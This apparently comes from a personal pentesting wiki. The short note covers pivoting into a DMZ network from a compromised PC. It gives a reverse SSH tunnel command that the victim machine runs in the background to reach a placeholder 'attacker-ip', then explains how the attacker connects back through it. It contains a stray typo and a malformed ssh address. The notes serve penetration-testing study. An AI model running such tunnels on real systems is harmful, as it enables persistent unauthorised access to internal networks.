## Goals
* To complement the [dynamic port forwarding](https://github.com/lethanhtung01011980/Notes/wiki/SSH-tunneling#dynamic-port-forwarding)
* To run any network tool through HTTP, SOCKS4, and SOCKS5 proxies.
* Attacker traffics ====> port 8080 of attacker =====> SSH reverse shell =======> auto-select port in victim PC (based on application protocol).

## Connect to DMZ networks via compromised DMZ PC
**In victim DZM PC**, to create reverse SSH tunnel from compromised DMZ PC to attacker PC
* `ssh -f -N root@attacker-ip -R 2222:127.0.0.1:22`
* -f: To run in background
* -N: Do not execute remote command. For port forwarding.
8 -R: Reverse

Attacker can ssh to DMZ PC
* ssh root@127.0.0.1:2222